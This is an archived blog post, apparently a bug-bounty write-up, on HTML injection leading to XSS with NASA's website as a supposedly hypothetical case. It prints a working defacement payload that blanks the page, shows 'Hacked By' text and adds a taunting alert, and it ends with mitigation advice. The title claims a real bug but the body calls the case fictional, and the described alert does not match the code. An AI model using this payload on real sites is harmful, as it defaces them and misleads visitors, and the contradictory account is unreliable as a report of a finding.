# How I found Bug on NASA

- **Source URL:** https://medium.com/@psychomong/how-i-found-bug-on-nasa-b2408e14aa17?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240702040008/https://medium.com/@psychomong/how-i-found-bug-on-nasa-b2408e14aa17
- **Fetched:** 2026-12-16
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/6569 (id 6569)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# How I found Bug on NASA

HTML INJECTION TO XSS

# HTML Injection to XSS on the NASA Website: A Deep Dive

In the world of cybersecurity, cross-site scripting (XSS) remains one of the most prevalent vulnerabilities. It allows attackers to inject malicious scripts into web pages viewed by others, potentially compromising sensitive information or user sessions. This blog post aims to explore the concept of HTML injection leading to XSS vulnerabilities, with a hypothetical case study on the NASA website.

# What is HTML Injection?

HTML injection is a type of web vulnerability that occurs when an attacker is able to inject HTML code into a web page. This can happen due to improper sanitization of user inputs. When HTML injection is exploited for XSS (cross-site scripting), it allows the attacker to execute malicious scripts in the context of the victim’s browser.

# Understanding XSS

Cross-site scripting (XSS) is a security vulnerability that enables attackers to inject malicious scripts into content from otherwise trusted websites. These scripts can hijack user sessions, deface websites, or redirect users to malicious sites.

# Types of XSS:

- **Stored XSS:** The malicious script is permanently stored on the target server, such as in a database.
- **Reflected XSS:** The malicious script is reflected off a web server, such as in an error message or search result.
- **DOM-based XSS:** The vulnerability exists in the client-side code rather than the server-side code.

# The Hypothetical Scenario: NASA Website

Let’s hypothesize a scenario where the NASA website has an HTML injection vulnerability that could lead to XSS. Note that this is a fictional example for educational purposes.

# Step-by-Step Exploitation

1. **Identifying the Vulnerable Input Field:** Suppose the NASA website has a search function where users can input search queries. If the input is not properly sanitized, it might be vulnerable to HTML injection.
2. **Crafting the Malicious Payload:** An attacker can craft a payload such as:

```
<script>
document.head.innerHTML = `<style>* {
  margin: 0;
  padding: 0;
}
.hacked {
  background: black;
  color: lime;
  height: 100vh;
  
  display: flex;
  justify-content: center;
  align-items: center;
  text-align: center;
  font-size: 3rem;
}</style>`;
document.body.innerHTML = `
<div class="hacked">
  <h1>Hacked By PSYCHOMONG HACKER</h1>
</div>
`;
window.addEventListener('click', e => alert('You have been hacked by PSYCHOMONG INDIA, TEST YOU, INDIAN HACKER NEVER UNDERESTIMATE US'));
</script>
```
**Injecting the Payload:** The attacker submits the payload through the vulnerable input field. If the website reflects this input back to the user without sanitization, the script will execute in the user’s browser.

**Execution and Impact:** When other users access the affected page, their browsers will execute the malicious script, resulting in an alert box with the message “XSS on NASA!” This could be replaced with more harmful actions like session hijacking or redirecting users to phishing sites.

# Mitigation Techniques

To prevent HTML injection and XSS vulnerabilities, web developers should adopt the following best practices:

- **Input Validation and Sanitization:** Always validate and sanitize user inputs. Use libraries and frameworks that provide built-in sanitization functions.
- **Output Encoding:** Encode data before rendering it to the browser. For example, convert characters like `<`, `>`, and `&` to their HTML entity equivalents.
- **Content Security Policy (CSP):** Implement CSP headers to restrict the sources from which scripts can be loaded and executed.
- **Security Libraries:** Utilize security libraries and frameworks that offer protection against XSS, such as OWASP’s AntiSamy.
- **Regular Security Audits:** Conduct regular security audits and code reviews to identify and fix potential vulnerabilities.

# Conclusion

HTML injection leading to XSS is a critical security issue that can have severe consequences if left unaddressed. By understanding the mechanics of these vulnerabilities and implementing robust security measures, developers can protect their websites and users from malicious attacks. While our example with the NASA website is hypothetical, it serves as a stark reminder of the importance of web security in any organization, including those as prestigious as NASA.

Remember, always practice ethical hacking and report vulnerabilities responsibly to the appropriate authorities to help improve the security landscape for everyone.

*This blog post is for educational purposes only. Always seek permission and follow legal guidelines before testing or exploiting any real-world systems.*

Thank You !!!

Happy Hacking !!!
